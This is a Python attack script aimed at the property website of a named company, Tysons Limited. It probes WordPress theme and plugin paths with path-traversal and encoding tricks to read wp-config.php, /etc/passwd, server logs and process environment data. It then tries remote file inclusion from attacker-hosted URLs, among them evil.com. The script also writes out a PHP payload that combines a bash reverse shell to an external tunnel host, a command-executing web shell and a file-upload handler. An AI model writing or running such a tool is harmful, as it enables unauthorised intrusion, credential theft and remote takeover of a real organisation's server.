#!/usr/bin/env python3
"""
Tysons Limited - LFI/RFI Reverse Shell
"""

import requests
import re
import time
import base64
from urllib.parse import quote

class LFIReverseShell:
    def __init__(self, target_url, ip, port):
        self.target = target_url
        self.ip = ip
        self.port = port
        self.session = requests.Session()
        
    def test_lfi(self):
        """Test for Local File Inclusion"""
        
        lfi_vectors = [
            # Theme files
            f"{self.target}/wp-content/themes/listivo/index.php?p=../../../../wp-config.php",
            f"{self.target}/wp-content/themes/listivo/header.php?file=../../../../wp-config.php",
            f"{self.target}/wp-content/themes/listivo/footer.php?theme=../../../../wp-config.php",
            
            # Plugin files
            f"{self.target}/wp-content/plugins/listivo-core/classes/loader.php?file=../../../../wp-config.php",
            f"{self.target}/wp-content/plugins/contact-form-7/includes/controller.php?file=../../../../wp-config.php",
            f"{self.target}/wp-content/plugins/elementor/includes/templates.php?template=../../../../wp-config.php",
            
            # Common LFI patterns
            f"{self.target}/?page=../../../../wp-config.php",
            f"{self.target}/?file=../../../../wp-config.php",
            f"{self.target}/?theme=../../../../wp-config.php",
            f"{self.target}/?template=../../../../wp-config.php",
            f"{self.target}/?p=../../../../wp-config.php",
            f"{self.target}/?cat=../../../../wp-config.php",
            f"{self.target}/?author=../../../../wp-config.php",
        ]
        
        # Try different encodings
        encoding_variants = [
            lambda x: x,
            lambda x: x.replace('../../', '....//....//'),
            lambda x: x.replace('/', '%2F'),
            lambda x: x.replace('.', '%2E'),
            lambda x: x.replace('wp-config.php', 'wp-config.php%00'),
            lambda x: x.replace('wp-config.php', 'wp-config.php\\.'),
            lambda x: x.replace('php', 'php%00'),
            lambda x: f"/{x}",
        ]
        
        for vector in lfi_vectors:
            for encode in encoding_variants:
                test_url = encode(vector)
                
                try:
                    response = self.session.get(test_url, timeout=3)
                    
                    if response.status_code == 200:
                        # Check for wp-config content
                        if 'DB_NAME' in response.text and 'DB_PASSWORD' in response.text:
                            print(f"[!] LFI FOUND! {test_url}")
                            return test_url
                        
                        # Check for file inclusion error
                        if 'failed to open stream' in response.text.lower():
                            print(f"[?] Possible LFI: {test_url}")
                            
                except Exception as e:
                    pass
        
        return None
    
    def exploit_rfi(self):
        """Test for Remote File Inclusion"""
        
        # RFI payloads
        rfi_payloads = [
            f"http://{self.ip}/shell.php",
            f"http://{self.ip}/shell.txt",
            f"http://{self.ip}:{self.port}/shell.php",
            f"http://evil.com/shell.php?={self.ip}:{self.port}",
        ]
        
        rfi_vectors = [
            f"{self.target}/wp-content/themes/listivo/index.php?p=",
            f"{self.target}/wp-content/plugins/listivo-core/classes/loader.php?file=",
            f"{self.target}/wp-content/plugins/contact-form-7/includes/controller.php?file=",
            f"{self.target}/?page=",
            f"{self.target}/?file=",
        ]
        
        for vector in rfi_vectors:
            for payload in rfi_payloads:
                test_url = vector + payload
                
                try:
                    response = self.session.get(test_url, timeout=3)
                    
                    if response.status_code == 200:
                        # Check if our shell was included
                        if 'reverse_shell' in response.text or 'connected' in response.text:
                            print(f"[!] RFI SUCCESS! {test_url}")
                            return test_url
                            
                except Exception as e:
                    pass
        
        return None
    
    def create_remote_shell(self):
        """Create PHP file for RFI"""
        
        # This would be served from attacker's server
        shell_code = f'''<?php
        // Reverse shell
        system("bash -c 'bash -i >& /dev/tcp/t3ymnco6c.localto.net/7818 0>&1'");
        
        // Web shell
        if(isset($_GET['cmd'])) {{
            echo "<pre>";
            system($_GET['cmd']);
            echo "</pre>";
        }}
        
        // File upload functionality
        if(isset($_FILES['file'])) {{
            move_uploaded_file($_FILES['file']['tmp_name'], $_FILES['file']['name']);
            echo "File uploaded: " . $_FILES['file']['name'];
        }}
        ?>
        '''
        
        return shell_code
    
    def execute(self):
        """Main execution"""
        
        print("="*60)
        print("🎯 Tysons Limited - LFI/RFI Reverse Shell")
        print("="*60)
        print(f"Target: {self.target}")
        print(f"Listener: {self.ip}:{self.port}")
        print("="*60)
        
        # Test LFI
        print("\n[*] Testing for LFI...")
        lfi_url = self.test_lfi()
        
        if lfi_url:
            print(f"\n[+] LFI found! Reading sensitive files...")
            
            # Try to read various files
            files_to_read = [
                'wp-config.php',
                '/etc/passwd',
                '/etc/hosts',
                '/var/log/apache2/access.log',
                '/var/log/nginx/access.log',
                '/proc/self/environ',
            ]
            
            for file in files_to_read:
                file_url = lfi_url.replace('wp-config.php', file)
                try:
                    response = self.session.get(file_url)
                    if response.status_code == 200 and len(response.text) > 0:
                        print(f"\n    [*] Reading: {file}")
                        print(f"    Content: {response.text[:200]}...")
                except:
                    pass
        
        # Test RFI
        print("\n[*] Testing for RFI...")
        rfi_url = self.exploit_rfi()
        
        if rfi_url:
            print(f"\n[+] RFI successful!")
            print(f"[+] Shell URL: {rfi_url}")
            print(f"[+] Use: {rfi_url}?cmd=whoami")
            print(f"[+] Reverse shell: {rfi_url}?reverse=1")

# Execute
if __name__ == "__main__":
    attacker_ip = "0.0.0.0"
    attacker_port = 4444
    
    shell = LFIReverseShell("https://www.tysons.co.ke/properties", attacker_ip, attacker_port)
    shell.execute()
